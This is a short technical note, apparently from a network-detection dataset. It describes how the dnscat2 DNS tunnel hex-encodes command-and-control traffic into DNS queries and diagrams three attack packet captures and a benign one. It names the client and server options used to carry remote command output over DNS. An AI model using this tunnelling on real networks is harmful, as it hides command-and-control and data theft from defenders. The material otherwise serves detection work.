# Mechanism: dnscat2 DNS tunnel (T1071.004)

**Who is who:** `generator` = dnscat2 C client 0.07 (the implant), `victim` = dnscat2 Ruby server 0.07 on UDP 53 (attack modes) or dnsmasq (benign). Addresses: see each `out/<trace>.md`.

```mermaid
sequenceDiagram
  participant C as dnscat client
  participant S as dnscat2 server :53
  C->>S: query TXT/CNAME/MX <hex(dnscat packet)>.updates.example.net (or dnscat.<hex>)
  S-->>C: answer carrying <hex(dnscat packet)> in TXT/CNAME/MX data
  loop session (SYN, MSG polls/data, FIN)
    C->>S: next hex-encoded packet
    S-->>C: hex-encoded reply
  end
```

dnscat2 encodes each tunnel packet (packet id, type, session id, sequence numbers, data) as lowercase hex and splits it into DNS labels. In domain mode the labels sit under the attacker's domain; without a domain the client prefixes "dnscat." so the server recognises its traffic.

## attack.pcap

```mermaid
sequenceDiagram
  participant C as dnscat --dns domain=updates.example.net
  participant S as dnscat2-server
  C->>S: <hex>.updates.example.net (exec session output)
  S-->>C: hex replies
```

## attack-plain.pcap

```mermaid
sequenceDiagram
  participant C as dnscat --no-encryption
  participant S as dnscat2-server --security=open
  C->>S: SYN, then MSG with exec output, then 1 s MSG polls (<hex>.updates.example.net)
  S-->>C: hex replies (NOERROR)
```

## attack-direct.pcap

```mermaid
sequenceDiagram
  participant C as dnscat --dns server=victim
  participant S as dnscat2-server
  C->>S: dnscat.<hex>
  S-->>C: hex replies
```

## benign.pcap

```mermaid
sequenceDiagram
  participant C as dig
  participant S as dnsmasq
  C->>S: A/AAAA/MX/TXT/SRV/PTR/CNAME lookups, 3 hash-style hex names
  S-->>C: answers
```

## References

- [MITRE ATT&CK T1071.004](https://attack.mitre.org/techniques/T1071/004/)
- [dnscat2 README and protocol docs](https://github.com/iagox86/dnscat2)
